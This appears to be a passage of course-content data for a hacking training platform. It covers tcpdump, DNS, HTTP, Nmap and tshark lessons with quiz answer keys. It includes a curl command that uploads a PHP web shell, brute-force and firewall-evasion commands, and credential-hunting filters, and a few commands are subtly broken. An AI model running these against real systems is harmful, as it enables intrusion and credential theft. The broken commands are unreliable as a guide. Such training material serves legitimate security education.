                  correctIndex: 0,
                  explanation: 'TCP is connection-oriented and reliable, like a certified letter.',
                },
                {
                  id: 'bcq-56',
                  question: 'Which common protocol uses UDP (not TCP)?',
                  options: [
                    'SSH on port 22',
                    'DNS on port 53',
                    'HTTP on port 80',
                    'RDP on port 3389',
                  ],
                  correctIndex: 1,
                  explanation: 'DNS uses UDP port 53, which lacks a handshake.',
                },
              ],
            },
            {
              title: 'Packet Analysis with tcpdump',
              instruction:
                `The terminal is your primary interface, and \`tcpdump\` is your microscope. To train like a hacker is to be able to read the raw heartbeat of the network without a GUI.

**Essential Filtering Mastery:**
\`\`\`bash
# Capture traffic on a specific interface (eth0)
sudo tcpdump -i eth0

# Capture only traffic coming FROM a specific target
sudo tcpdump src <target_ip>

# Capture traffic on a specific port (HTTP)
sudo tcpdump port 80
\`\`\`

**Advanced Data Extraction:**
\`\`\`bash
# Show packet contents in Hex and ASCII (X-Ray vision)
sudo tcpdump -nvvv -X -s 0 host <target_ip>

# Save traffic to a .pcap file for later analysis in Wireshark
sudo tcpdump -i any -w evidence.pcap

# Read an existing .pcap file through the terminal
tcpdump -r evidence.pcap
\`\`\`

**Operative Drills:**
\`\`\`bash
# Filter for ONLY SYN packets (Spot incoming port scans)
sudo tcpdump 'tcp[tcpflags] & (tcp-syn) != 0'

# Identify the 'User-Agent' in a web request using grep on tcpdump
sudo tcpdump -A -s 0 'tcp port 80' | grep -i "User-Agent"

# Monitor for 'Cleartext' passwords over FTP or Telnet
sudo tcpdump -A -ni any 'tcp port 21'
\`\`\`

**Performance & Stealth:**
\`\`\`bash
# Run in 'Quiet' mode to see only the basics
sudo tcpdump -q

# Don't resolve hostnames (Speeds up the capture)
sudo tcpdump -n
\`\`\`

*Challenge:* Start \`tcpdump\` in one terminal window. In another, run an \`nmap\` scan against \`localhost\`. Can you identify the exact moment the scan hits your machine? What flags do you see?`,
              image: 'step-04.webp',
              quiz: [
                {
                  id: 'bcq-57',
                  question: 'Which tcpdump flag limits capture to only traffic on port 80?',
                  options: [
                    'tcpdump port 80',
                    'tcpdump src 80',
                    'tcpdump -i eth0 80',
                    'tcpdump host 80',
                  ],
                  correctIndex: 0,
                  explanation: 'tcpdump port 80 captures only traffic on port 80.',
                },
                {
                  id: 'bcq-58',
                  question: 'Which tcpdump option saves captured traffic to a .pcap file for later analysis in Wireshark?',
                  options: [
                    '-w evidence.pcap',
                    '-r evidence.pcap',
                    '-n evidence.pcap',
                    '-q evidence.pcap',
                  ],
                  correctIndex: 0,
                  explanation: '-w writes raw packets to a .pcap file; -r reads one back.',
                },
              ],
            },
          ],
        },
        {
          id: 'room2',
          title: 'DNS, HTTP & Common Protocols',
          overview:
            "The web isn't just a collection of pages; it's a massive, interconnected network of protocols that were never built for security. In this room, you will learn to exploit the 'phonebook' of the internet (DNS) and the 'backbone' of the web (HTTP), uncovering the hidden paths and misconfigurations that lead to total system compromise.",
          estimatedMinutes: 35,
          steps: [
            {
              title: 'DNS: The Internet\'s Phonebook',
              instruction:
                `DNS (Domain Name System) is a goldmine for an Qyvora operative. It translates human names into IP addresses, but it often reveals much more about a target's internal infrastructure than intended.

\`\`\`diagram
id: dns-resolution
caption: Your client asks once; the resolver does all the walking.
\`\`\`

**Standard Query Drills:**
\`\`\`bash
# Query the 'A' record (IPv4 address)
dig <target_domain>

# Query the 'MX' records (Identify mail servers)
dig <target_domain> MX

# Query 'TXT' records (Often contains security policies like SPF/DKIM)
dig <target_domain> TXT
\`\`\`

**Advanced Enumeration:**
\`\`\`bash
# Use a specific DNS server for your query (e.g., the target's NS)
dig @<nameserver_ip> <target_domain>

# Reverse DNS lookup (Map an IP back to a name)
dig -x <target_ip>

# List ALL common record types at once
dig <target_domain> ANY
\`\`\`

**The Holy Grail: Zone Transfers (AXFR):**
A successful Zone Transfer gives you a complete list of EVERY subdomain.
\`\`\`bash
# Attempt a Zone Transfer against the target's name server
dig axfr @<nameserver_ip> <target_domain>

# Use 'host' as an alternative way to attempt AXFR
host -l <target_ip> <nameserver_ip>
\`\`\`

**Automation & Brute Force:**
\`\`\`bash
# Brute force subdomains using a wordlist and a simple loop
for sub in $(cat subdomains.txt); do host $sub.<target_domain>; done

# Use 'nslookup' for interactive queries
nslookup
> set type=mx
> <target_domain>
\`\`\`

**Security Analysis:**
\`\`\`bash
# Check the 'SOA' (Start of Authority) for timing information
dig <target_domain> SOA

# Identify the 'TTL' (Time to Live) to see how long records are cached
dig <target_domain> +noall +answer
\`\`\`

*Operative Insight:* A misconfigured DNS server is like leaving your internal network map on a park bench. Always check for AXFR vulnerabilities first.`,
              image: 'step-01.webp',
              quiz: [
                {
                  id: 'bcq-59',
                  question: "Which DNS query returns a complete copy of a domain's records and, if misconfigured, reveals every subdomain?",
                  options: [
                    'AXFR (Zone Transfer)',
                    'MX record query',
                    'Reverse DNS lookup',
                    'SOA query',
                  ],
                  correctIndex: 0,
                  explanation: 'A successful AXFR zone transfer lists every subdomain.',
                },
                {
                  id: 'bcq-60',
                  question: 'Which dig command performs a reverse DNS lookup, mapping an IP back to a name?',
                  options: [
                    'dig -x <target_ip>',
                    'dig <domain> MX',
                    'dig <domain> ANY',
                    'dig @<ns> <domain>',
                  ],
                  correctIndex: 0,
                  explanation: 'dig -x performs reverse DNS to map an IP to a hostname.',
                },
              ],
            },
            {
              title: 'HTTP: The Backbone of the Web',
              instruction:
                `To train like a hacker is to speak HTTP fluently. Every web attack starts with a request and ends with a response. You must learn to read the headers, understand the methods, and manipulate the state.

\`\`\`diagram
id: http-request-response
caption: The browser sends a request; the server answers with a status, headers, and a body.
\`\`\`

**Mastering Curl (The Operative's Tool):**
\`\`\`bash
# Fetch the content of a target page
curl http://<target_ip>

# See the full request and response headers (-v for Verbose)
curl -v http://<target_ip>

# Fetch ONLY the response headers (Fingerprinting)
curl -I http://<target_ip>
\`\`\`

**Advanced Request Manipulation:**
\`\`\`bash
# Spoof your 'User-Agent' to look like a mobile device or a crawler
curl -H "User-Agent: Googlebot/2.1" http://<target_ip>

# Follow redirects (-L) and ignore SSL errors (-k)
curl -Lk http://<target_ip>

# Send custom cookies to test for session vulnerabilities
curl -b "session=hacker_token; user=admin" http://<target_ip>/dashboard
\`\`\`

**HTTP Methods & Their Abuse:**
\`\`\`bash
# Check which methods are allowed on a target (OPTIONS)
curl -X OPTIONS http://<target_ip> -v

# Attempt to upload a file via the dangerous PUT method
curl -X PUT -d "<?php system($_GET['cmd']); ?>" http://<target_ip>/shell.php

# Send data via POST (Common for login forms)
curl -d "user=admin&pass=admin123" -X POST http://<target_ip>/login
\`\`\`

**Data Extraction & API Testing:**
\`\`\`bash
# Send a JSON payload to an API endpoint
curl -X POST -H "Content-Type: application/json" -d '{"id": 1}' http://<target_ip>/api

# Save a downloaded file with a specific name
curl -o local_tool.sh http://<target_ip>/tools/remote_tool.sh
\`\`\`

**Header Analysis:**
\`\`\`bash
# Check for 'Security Headers' (or their absence)
curl -s -I http://<target_ip> | grep -E "Strict-Transport|Content-Security|X-Frame"
\`\`\`

*Hacker's Strategy:* The \`X-Powered-By\` and \`Server\` headers are your best friends. They tell you exactly what software to research for known exploits.`,
              image: 'step-02.webp',
              quiz: [
                {
                  id: 'bcq-61',
                  question: 'Which curl flag fetches ONLY the response headers (useful for fingerprinting)?',
                  options: [
                    'curl -I <target>',
                    'curl <target>',
                    'curl -Lk <target>',
                    'curl -X POST <target>',
                  ],
                  correctIndex: 0,
                  explanation: 'curl -I HEAD request returns only the response headers.',
                },
                {
                  id: 'bcq-62',
                  question: 'Which HTTP method, if enabled, allows an attacker to upload files such as a web shell?',
                  options: [
                    'PUT',
                    'GET',
                    'DELETE',
                    'OPTIONS',
                  ],
                  correctIndex: 0,
                  explanation: 'PUT lets you write files to the server if it is enabled.',
                },
              ],
            },
            {
              title: 'Common Protocols: FTP, SSH & SMTP',
              instruction:
                `The web is only one part of the surface. Qyvora operatives must also master the 'management' protocols that keep servers running. These are often the first place an attacker looks for weak credentials.

**SSH (Secure Shell):**
\`\`\`bash
# Connect to a target via SSH
ssh hacker@<target_ip>

# Execute a command remotely without opening a full shell
ssh hacker@<target_ip> "ls -la /var/www"

# Check the SSH server's version (Banner Grabbing)
nc -vn <target_ip> 22
\`\`\`

**FTP (File Transfer Protocol):**
\`\`\`bash
# Attempt an 'Anonymous' login (Username: anonymous, Password: <any>)
ftp <target_ip>

# List all files recursively on an FTP server
nmap --script ftp-anon,ftp-libwrap,ftp-proftpd-backdoor -p 21 <target_ip>
\`\`\`

**SMTP (Simple Mail Transfer Protocol):**
\`\`\`bash
# Interact with a mail server to verify users (VRFY)
nc -vn <target_ip> 25
HELO <target_ip>
VRFY admin
VRFY root
\`\`\`

**Automated Enumeration:**
\`\`\`bash
# Use nmap scripts to audit these protocols
sudo nmap -sV -sC -p 21,22,25 <target_ip>

# Brute force SSH with a common password list (Use with caution)
# hydra -l root -P passwords.txt ssh://<target_ip>
\`\`\`

**Network Service Discovery:**
\`\`\`bash
# See which local services are running and accessible
sudo ss -tulnp

# Monitor for traffic on these management ports
sudo tcpdump -i any port 21 or port 22 or port 25
\`\`\`

*Training Task:* Use \`nc\` to connect to port 22 on your local machine. Can you identify the SSH version? Research the most famous vulnerability for that version.`,
              image: 'step-03.webp',
              quiz: [
                {
                  id: 'bcq-63',
                  question: 'Which SMTP command is used to verify whether a username exists on a mail server?',
                  options: [
                    'VRFY',
                    'HELO',
                    'MAIL FROM',
                    'QUIT',
                  ],
                  correctIndex: 0,
                  explanation: 'VRFY lets you test whether a user exists, enabling user enumeration.',
                },
                {
                  id: 'bcq-64',
                  question: 'Which login is a common misconfiguration on FTP servers that allows unauthenticated access?',
                  options: [
                    'Anonymous login',
                    'Root login',
                    'Admin login',
                    'Guest shell',
                  ],
                  correctIndex: 0,
                  explanation: 'Anonymous FTP (username: anonymous) often allows unauthenticated access.',
                },
              ],
            },
            {
              title: 'Protocol Analysis & Workflow',
              instruction:
                `To become an Qyvora Hacker, you must move beyond running tools and start thinking in workflows. A professional engagement isn't a single command; it's a sequence of observations and reactions.

**The Recon Pipeline:**
\`\`\`bash
# 1. Identify the target's IP from its domain
TARGET_IP=$(dig +short <target_ip>)

# 2. Map the open ports (TCP)
sudo nmap -sS -p- --min-rate 5000 $TARGET_IP -oN scan.txt

# 3. Targeted version detection on open ports
# Replace $PORTS with the ports found in step 2
sudo nmap -sV -sC -p 22,80,443 $TARGET_IP
\`\`\`

**Advanced Banner Grabbing:**
\`\`\`bash
# Use a loop to grab banners from multiple ports
for port in 21 22 25 80; do (echo > /dev/tcp/<target_ip>/$port) >/dev/null 2>&1 && echo "$port is open"; done

# Use 'whatweb' to identify the technologies behind a website
whatweb http://<target_ip>
\`\`\`

**Traffic Interception Drills:**
\`\`\`bash
# Capture and display only the HTTP 'Host' headers in a PCAP
tshark -r capture.pcap -Y http -T fields -e http.host | sort -u

# Extract FTP usernames from a network capture
tshark -r capture.pcap -Y "ftp.request.command == USER" -T fields -e ftp.request.arg
\`\`\`

**Practical Drill:**
\`\`\`bash
# Use 'telnet' to manually talk to an HTTP server (Rarely used, but great for learning)
telnet <target_ip> 80
GET / HTTP/1.0
Host: <target_ip>
(Press Enter twice)
\`\`\`

**Clean Data Extraction:**
\`\`\`bash
# Extract only the IP addresses from an nmap scan output
grep -oE "\b([0-9]{1,3}\\.){3}[0-9]{1,3}\b" scan.txt | sort -u
\`\`\`

*Final Insight:* Networking isn't about memorizing ports; it's about understanding the "conversation" between machines. If you can hear the conversation, you can join it. If you can join it, you can control it.`,
              image: 'step-04.webp',
              quiz: [
                {
                  id: 'bcq-65',
                  question: 'Which tool identifies the technologies behind a website?',
                  options: [
                    'whatweb',
                    'nc',
                    'tshark',
                    'telnet',
                  ],
                  correctIndex: 0,
                  explanation: 'whatweb fingerprints web technologies.',
                },
                {
                  id: 'bcq-66',
                  question: 'Using a loop with /dev/tcp to test ports is an example of:',
                  options: [
                    'Banner grabbing without installing tools',
                    'TCP SYN scanning',
                    'UDP flooding',
                    'DNS zone transfer',
                  ],
                  correctIndex: 0,
                  explanation: 'The /dev/tcp loop is a shell-only way to test open ports.',
                },
              ],
            },
          ],
        },
        {
          id: 'room3',
          title: 'Network Scanning & Enumeration',
          overview:
            "Enumeration is the most critical phase of any engagement. If you don't find it, you can't hack it. In this room, you will master Nmap from first principles, learning to bypass filters and map complex networks like a professional Qyvora operative.",
          estimatedMinutes: 40,
          steps: [
            {
              title: 'Nmap Mastery: The Operative\'s Pulse',
              instruction:
                `Nmap (Network Mapper) is more than a scanner; it's a protocol analyzer and service investigator. To train like a hacker is to understand exactly what each flag does to the wire and how the target reacts.

\`\`\`diagram
id: nmap-scan-types
caption: Open, closed, and filtered — every scan result is one of these states.
\`\`\`

**Core Scan Archetypes:**
\`\`\`bash
# The Default 'Stealth' Scan (SYN Scan)
sudo nmap -sS -T4 <target_ip>

# Connect Scan (TCP Handshake) - No root required
nmap -sT -T4 <target_ip>

# UDP Scan (Essential for finding hidden services)
sudo nmap -sU <target_ip>
\`\`\`

**Timing & Performance Optimization:**
\`\`\`bash
# 'Paranoid' scan to evade older IDS/IPS (-T0)
sudo nmap -sS -T0 <target_ip>

# 'Aggressive' scan for fast results on stable networks (-T4)
sudo nmap -sS -T4 <target_ip>

# Scan all 65,535 ports with high speed
sudo nmap -p- --min-rate 10000 <target_ip>
\`\`\`

**Evading Firewalls & IDS:**
\`\`\`bash
# Fragment packets to bypass simple packet filters
sudo nmap -f <target_ip>

# Use a specific source port (e.g., 53 or 80) to bypass rules
sudo nmap --source-port 53 <target_ip>

# Add random data (Padding) to packets to change their signature
sudo nmap --data-length 25 <target_ip>
\`\`\`

**OS & Service Fingerprinting:**
\`\`\`bash
# Attempt to identify the Operating System
sudo nmap -O <target_ip>

# Intense service version detection
sudo nmap -sV --version-intensity 9 <target_ip>

# The 'Aggressive' all-in-one flag (-A)
# (Equivalent to -sV -O -sC --traceroute)
sudo nmap -A <target_ip>
\`\`\`

**Packet-Level Observation:**
\`\`\`bash
# See exactly what Nmap is sending and receiving in real-time
sudo nmap -sS -p 80 --packet-trace <target_ip>

# Show why Nmap thinks a port is in a certain state
sudo nmap -sS -p 80 --reason <target_ip>
\`\`\`

**Output Management for Reporting:**
\`\`\`bash
# Save output in 'Greppable' format for easy parsing
nmap -sS <target_ip> -oG scan_results.txt

# Save in XML for importing into tools like Metasploit
nmap -sS <target_ip> -oX scan_results.xml

# Use 'Aleeet' format for a classic hacker look (-oN)
nmap -sS <target_ip> -oS -
\`\`\`

*Operative Drill:* Perform an \`-sS\` scan and an \`-sT\` scan while running \`tcpdump\`. Which one completes the handshake? Which one sends a \`RST\`?`,
              image: 'step-01.webp',
              quiz: [
                {
                  id: 'bcq-67',
                  question: "Which Nmap scan is a half-open 'stealth' SYN scan that does not complete the TCP handshake?",
                  options: [
                    'sudo nmap -sS -T4 <target>',
                    'nmap -sT -T4 <target>',
                    'nmap -sU <target>',
                    'nmap -f <target>',
                  ],
                  correctIndex: 0,
                  explanation: "-sS is the SYN 'stealth' scan, which does not complete the handshake.",
                },
                {
                  id: 'bcq-68',
                  question: 'Which Nmap flag enables OS detection?',
                  options: [
                    '-O',
                    '-sV',
                    '-f',
                    '-sC',
                  ],
                  correctIndex: 0,
                  explanation: "-O attempts to identify the target's operating system.",
                },
              ],
            },
            {
              title: 'Interrogating Services & Versions',
              instruction:
                `Knowing a port is 'open' is only 10% of the job. To become a hacker, you must identify exactly what is running behind that port, its version, and its potential weaknesses.

**Advanced Version Discovery:**
\`\`\`bash
# Version detection with specific port targeting
sudo nmap -sV -p 22,80,443,445 <target_ip>

# Guess the OS if detection isn't 100% sure
sudo nmap -O --osscan-guess <target_ip>
\`\`\`

**Identifying Web Technologies:**
\`\`\`bash
# Grab the HTTP title and server headers
nmap -p 80 --script http-title,http-headers <target_ip>

# Enumerate common directories and files
nmap -p 80 --script http-enum <target_ip>
\`\`\`

**Vulnerability Research Workflow:**
Once you have a version (e.g., Apache 2.4.41), search for exploits immediately.
\`\`\`bash
# Search for exploits in the local database
searchsploit "Apache 2.4.41"

# Search specifically for remote exploits
searchsploit "Apache 2.4.41" | grep -i "remote"
\`\`\`

**Interrogating SMB (Windows Sharing):**
\`\`\`bash
# Identify the OS and computer name via SMB
nmap -p 445 --script smb-os-discovery <target_ip>

# List shared folders (Requires guest or valid credentials)
nmap -p 445 --script smb-enum-shares <target_ip>
\`\`\`

**Interrogating Databases:**
\`\`\`bash
# Check if MySQL allows anonymous login
nmap -p 3306 --script mysql-empty-password <target_ip>

# Get the MySQL version and configuration info
nmap -p 3306 --script mysql-info <target_ip>
\`\`\`

**Banners & Raw Interaction:**
\`\`\`bash
# Manually grab a banner using netcat
nc -vn <target_ip> 80
HEAD / HTTP/1.0
(Enter)

# Use 'telnet' for services that expect raw text
telnet <target_ip> 25
\`\`\`

*Hacker's Strategy:* If Nmap reports a port as 'Filtered,' it means a firewall is dropping the packets. Try changing your source port to 53 or 88 — firewalls often trust traffic from DNS or Kerberos ports.`,
              image: 'step-02.webp',
              quiz: [
                {
                  id: 'bcq-69',
                  question: 'Once you identify a software version (e.g. Apache 2.4.41), which tool searches a local database for matching exploits?',
                  options: [
                    'searchsploit',
                    'whatweb',
                    'theHarvester',
                    'gobuster',
                  ],
                  correctIndex: 0,
                  explanation: 'searchsploit looks up known exploits for the given version.',
                },
                {
                  id: 'bcq-70',
                  question: 'Which Nmap script lists shared folders on a Windows SMB service?',
                  options: [
                    'smb-enum-shares',
                    'smb-os-discovery',
                    'mysql-info',
                    'http-title',
                  ],
                  correctIndex: 0,
                  explanation: 'smb-enum-shares enumerates shared folders on port 445.',
                },
              ],
            },
            {
              title: 'The Nmap Scripting Engine (NSE)',
              instruction:
                `The NSE is what transforms Nmap into a world-class vulnerability scanner. As an Qyvora operative, you must master these scripts to automate the discovery of misconfigurations and exploitable flaws.

**Using Script Categories:**
\`\`\`bash
# Run all 'Default' and 'Safe' scripts
nmap -sC <target_ip>

# Scan for common vulnerabilities (Very noisy!)
nmap --script vuln <target_ip>

# Discover network information without being intrusive
nmap --script discovery <target_ip>
\`\`\`

**Targeted Vulnerability Checks:**
\`\`\`bash
# Check for the famous 'EternalBlue' (SMB) vulnerability
nmap -p 445 --script smb-vuln-ms17-0<target_ip>

# Check for 'Heartbleed' (SSL/TLS)
nmap -p 443 --script ssl-heartbleed <target_ip>

# Check for Shellshock (Web)
nmap -p 80 --script http-shellshock --script-args uri=/cgi-bin/test.cgi <target_ip>
\`\`\`

**Brute Force via NSE:**
\`\`\`bash
# Brute force FTP credentials
nmap -p 21 --script ftp-brute --script-args userdb=users.txt,passdb=pass.txt <target_ip>

# Brute force HTTP Basic Auth
nmap -p 80 --script http-brute <target_ip>
\`\`\`

**Advanced Script Management:**
\`\`\`bash
# Find scripts related to a specific keyword
ls /usr/share/nmap/scripts/ | grep -i "smb"

# Read the help documentation for a specific script
nmap --script-help http-title

# Update the NSE script database
sudo nmap --script-updatedb
\`\`\`

**Analyzing Script Output:**
\`\`\`bash
# Run a script with increased verbosity to see the details
nmap -p 443 --script ssl-cert -vv <target_ip>

# Debug a script if it's not working as expected
nmap -p 80 --script http-enum --script-trace <target_ip>
\`\`\`

**Combining Multiple Scripts:**
\`\`\`bash
# Run multiple related scripts at once
nmap -p 80 --script http-title,http-headers,http-methods,http-enum <target_ip>
\`\`\`

*Operative Drill:* Browse \`/usr/share/nmap/scripts/\`. Find a script you've never used, read its code, and explain to yourself how it detects a vulnerability. This is how you move from tool-user to tool-master.`,
              image: 'step-03.webp',
              quiz: [
                {
                  id: 'bcq-71',
                  question: 'Which Nmap command runs all default and safe scripts?',
                  options: [
                    'nmap -sC <target>',
                    'nmap --script vuln <target>',
                    'nmap -p- <target>',
                    'nmap -O <target>',
                  ],
                  correctIndex: 0,
                  explanation: '-sC runs the default and safe script categories.',
                },
                {
                  id: 'bcq-72',
                  question: "Which NSE script checks for the famous 'EternalBlue' SMB vulnerability?",
                  options: [
                    'smb-vuln-ms17-010',
                    'ssl-heartbleed',
                    'http-shellshock',
                    'ftp-brute',
                  ],
                  correctIndex: 0,
                  explanation: 'smb-vuln-ms17-010 checks for EternalBlue (MS17-010).',
                },
              ],
            },
            {
              title: 'Building a Professional Recon Workflow',
              instruction:
                `Elite Qyvora operatives don't just run commands; they follow a repeatable, structured workflow that ensures no target is missed. This step teaches you to build a 'Recon Pipeline' that moves from wide discovery to deep exploitation.

**Step 1: Discover Live Hosts:**
\`\`\`bash
# Scan a subnet for live machines and save their IPs
nmap -sn <target_subnet> -oG - | awk '/Up$/{print $2}' > targets.txt

# Verify the count of targets discovered
wc -l targets.txt
\`\`\`

**Step 2: Rapid Port Mapping:**
\`\`\`bash
# Fast scan of all 65k ports on discovered targets
sudo nmap -p- --min-rate 5000 -iL targets.txt -oN all_ports.txt

# Extract the open ports into a comma-separated list
grep "open" all_ports.txt | cut -d "/" -f 1 | tr '\n' ',' | sed 's/,$//'
\`\`\`

**Step 3: Deep Enumeration Pipeline:**
\`\`\`bash
# Targeted scan using the ports found in the previous step
# (Example assuming ports 22,80,445 were found)
sudo nmap -sV -sC -p 22,80,445 -iL targets.txt -oA deep_recon
\`\`\`

**Automation & Scripting:**
\`\`\`bash
# A simple bash one-liner to check a list of IPs for port 80
for ip in $(cat targets.txt); do nc -zw1 $ip 80 && echo "$ip has HTTP open"; done

# Use 'masscan' for incredibly fast scans across massive ranges
# sudo masscan -p80,443 <target_subnet> --rate 1000
\`\`\`

**Cleaning and Formatting Data:**
\`\`\`bash
# Extract service versions for your final report
grep "open" deep_recon.nmap | awk '{print $1, $4, $5, $6}'

# Generate a list of unique web servers found
grep "http" deep_recon.nmap | grep "open" | awk '{print $4, $5}' | sort -u
\`\`\`

**Maintaining a Paper Trail:**
\`\`\`bash
# Log your terminal session to a file
script -a engagement_log.txt

# Take a screenshot of your most important findings
# (Always keep proof of your compromise!)
\`\`\`

*Final Challenge:* Create a bash script that takes a single IP address, finds all open ports, and then automatically runs the \`vuln\` script category against only those ports. Output the result to a file named \`VULN_REPORT.txt\`. Congratulations, Operative.`,
              image: 'step-04.webp',
              quiz: [
                {
                  id: 'bcq-73',
                  question: "What is the first step of the 'Recon Pipeline' described in this step?",
                  options: [
                    'Discover live hosts on the subnet',
                    'Run the vuln script category',
                    'Extract service versions',
                    'Take screenshots',
                  ],
                  correctIndex: 0,
                  explanation: 'The pipeline starts by discovering live hosts with nmap -sn.',
                },
                {
                  id: 'bcq-74',
                  question: 'Which command logs your entire terminal session to a file for a paper trail?',
                  options: [
                    'script -a engagement_log.txt',
                    'history -c',
                    'whois domain',
                    'grep open scan.txt',
                  ],
                  correctIndex: 0,
                  explanation: 'script -a appends a recording of your session to a log file.',
                },
              ],
            },
          ],
        },
        {
          id: 'room4',
          title: 'Packet Analysis',
          overview:
            "A hacker who cannot read traffic is blind. Packet analysis is the art of seeing through the noise and identifying the exact data that flows through the Qyvora network. In this room, you will master Wireshark and Tshark, learning to extract credentials, analyze protocols, and reconstruct entire conversations from raw network captures.",
          estimatedMinutes: 35,
          steps: [
            {
              title: 'Wireshark: The Operative\'s X-Ray',
              instruction:
                `Wireshark is the industry-standard tool for microscopic network analysis. To train like a hacker is to understand that every bit in a packet has a purpose. Whether you're hunting for cleartext passwords or analyzing a custom C2 protocol, Wireshark is your X-Ray vision.

**Mastering the Tshark CLI:**
Professional Qyvora operatives often work on remote servers without a GUI. \`tshark\` is the command-line equivalent of Wireshark.
\`\`\`bash
# Capture traffic on eth0 and show only HTTP hosts
sudo tshark -i eth0 -Y http -T fields -e http.host

# Read a PCAP file and count packets per protocol
tshark -r capture.pcap -z io,phs

# Extract all unique IP addresses from a capture
tshark -r capture.pcap -T fields -e ip.src -e ip.dst | tr '\t' '\n' | sort -u
\`\`\`

**Interface & Capture Control:**
\`\`\`bash
# List all available interfaces for capture
tshark -D

# Capture and save with a ring buffer (prevent disk filling)
sudo tshark -i eth0 -b duration:3600 -b files:24 -w rolling_capture.pcap

# Capture only a specific number of packets and then exit
tshark -c 100 -i eth0
\`\`\`

**Deep Protocol Dissection:**
\`\`\`bash
# See the 'EtherType' field in the Ethernet layer
tshark -r capture.pcap -T fields -e eth.type | head -n 10

# Identify the IP version and Header Length
tshark -r capture.pcap -T fields -e ip.version -e ip.hdr_len | head -n 10
\`\`\`

**Advanced Statistics:**
\`\`\`bash
# Show a summary of every TCP conversation in the capture
tshark -r capture.pcap -z conv,tcp

# Show DNS query statistics
tshark -r capture.pcap -z dns,tree
\`\`\`

**Operative Drills:**
\`\`\`bash
# Find the top 10 most frequent destination ports
tshark -r capture.pcap -T fields -e tcp.dstport | sort | uniq -c | sort -rn | head -n 10

# Identify packets with an unusually large 'Time-to-Live' (TTL)
tshark -r capture.pcap -Y "ip.ttl > 128"
\`\`\`

*Hacker's Insight:* In the "Packet Details" pane of Wireshark, the OSI layers are stacked from bottom to top. Always look at the **EtherType** field to see which Layer 3 protocol (like IPv4 or IPv6) is being carried.`,
              image: 'step-01.webp',
              quiz: [
                {
                  id: 'bcq-75',
                  question: 'What is tshark?',
                  options: [
                    'The command-line equivalent of Wireshark for analyzing network captures',
                    'A GUI packet editor',
                    'A port scanner',
                    'A DNS tool',
                  ],
                  correctIndex: 0,
                  explanation: 'tshark is the CLI version of Wireshark for remote/GUI-less analysis.',
                },
                {
                  id: 'bcq-76',
                  question: 'In the Wireshark packet details pane, which field shows which Layer 3 protocol is being carried?',
                  options: [
                    'EtherType',
                    'TTL',
                    'TCP flags',
                    'Sequence number',
                  ],
                  correctIndex: 0,
                  explanation: 'The EtherType field in the Ethernet layer indicates the Layer 3 protocol.',
                },
              ],
            },
            {
              title: 'Advanced Display Filters',
              instruction:
                `Display filters are your most powerful weapon in the war against noise. To become a hacker, you must be able to filter through millions of packets to find the 'needle in the haystack', the one packet containing the password.

**Attack Detection Filters:**
\`\`\`bash
# Detect potential ARP Spoofing (Multiple MACs for one IP)
tshark -r capture.pcap -Y "arp.duplicate-address-frame"

# Detect a TCP SYN Flood (High volume of SYNs without ACKs)
tshark -r capture.pcap -Y "tcp.flags.syn == 1 and tcp.flags.ack == 0"

# Spot DNS Tunneling (Unusually long subdomains)
tshark -r capture.pcap -Y "dns.qry.name.len > 50"
\`\`\`

**Credential Hunting Filters:**
\`\`\`bash
# Find cleartext HTTP POST data (logins, passwords)
tshark -r capture.pcap -Y 'http.request.method == "POST" and http contains "pass"'

# Extract FTP credentials (USER and PASS commands)
tshark -r capture.pcap -Y "ftp.request.command == USER || ftp.request.command == PASS"
\`\`\`

**Logical Filter Combinations:**
\`\`\`bash
# Filter for HTTPS traffic excluding your own IP
tshark -r capture.pcap -Y "tcp.port == 443 and ip.addr != <remote_server_ip>"

# Show only DNS responses that took longer than 1 second
tshark -r capture.pcap -Y "dns.time > 1.0"
\`\`\`

**Custom Output Formatting:**
\`\`\`bash
# Extract the Source IP and HTTP Host into a CSV-like format
tshark -r capture.pcap -Y http -T fields -e ip.src -e http.host -E separator=,

# Extract SSL/TLS Server Names (SNI) to see what sites are being visited
tshark -r capture.pcap -Y tls.handshake.type==1 -T fields -e tls.handshake.extensions_server_name
\`\`\`

**Advanced TCP Analysis:**
\`\`\`bash
# Find packets with the 'RST' flag set (Connections being forcibly closed)
tshark -r capture.pcap -Y "tcp.flags.reset == 1"

# Identify TCP retransmissions (Indicates a poor or monitored connection)
tshark -r capture.pcap -Y "tcp.analysis.retransmission"
\`\`\`

*Training Task:* Create a Tshark filter that shows only traffic between your machine and \`<target_ip>\`, excluding any SSH or HTTP traffic. What protocols are left?`,
              image: 'step-02.webp',
              quiz: [
                {
                  id: 'bcq-77',
                  question: 'Which tshark filter detects a TCP SYN flood (many SYNs without ACKs)?',
                  options: [
                    'tcp.flags.syn == 1 and tcp.flags.ack == 0',
                    'tcp.flags.reset == 1',
                    'dns.qry.name.len > 50',
                    'arp.duplicate-address-frame',
                  ],
                  correctIndex: 0,
                  explanation: 'SYNs with ack==0 indicate a SYN flood.',
                },
                {
                  id: 'bcq-78',
                  question: 'Which filter identifies unusually long subdomains, a sign of DNS tunneling?',
                  options: [
                    'dns.qry.name.len > 50',
                    'tcp.port == 443',
                    "http contains 'pass'",
                    'ip.ttl > 128',
                  ],
                  correctIndex: 0,
                  explanation: 'Very long DNS query names are a classic exfiltration/tunneling signal.',
                },
              ],
            },
            {
              title: 'Following & Reconstructing Streams',
              instruction:
                `Raw packets are just fragments. To truly understand an engagement, an Qyvora operative must reconstruct these fragments into a human-readable conversation. Following a stream allows you to see exactly what an attacker sent and what the server replied.

**Stream Reconstruction with Tshark:**
\`\`\`bash
# Follow the first TCP stream (Stream 0) and display in hex/ascii
tshark -r capture.pcap -z follow,tcp,ascii,0

# Reconstruct all HTTP objects (images, files) from a capture
tshark -r capture.pcap --export-objects http,./output_dir
\`\`\`

**Extracting File Data:**
\`\`\`bash
# Extract the raw payload of a specific TCP stream
tshark -r capture.pcap -q -z follow,tcp,raw,0 | tail -n +7 | xxd -r -p > reconstructed_file.bin

# Identify the type of an extracted file
file reconstructed_file.bin
\`\`\`

**Reconstructing Web Conversations:**
\`\`\`bash
# See the full HTTP request and response for a specific stream
tshark -r capture.pcap -Y "tcp.stream == 5" -V | grep -E "Hypertext|Method|Status"
\`\`\`

**Advanced Data Extraction:**
\`\`\`bash
# Extract every URL requested in the capture
tshark -r capture.pcap -Y http.request -T fields -e http.request.full_uri | sort -u

# Extract email addresses from SMTP traffic
tshark -r capture.pcap -Y "smtp" -T fields -e smtp.mail_from -e smtp.rcpt_to
\`\`\`

**Handling Encrypted Traffic:**
In the engagement, you may be given an RSA private key to decrypt traffic.
\`\`\`bash
# Decrypt SSL/TLS traffic using a private key file
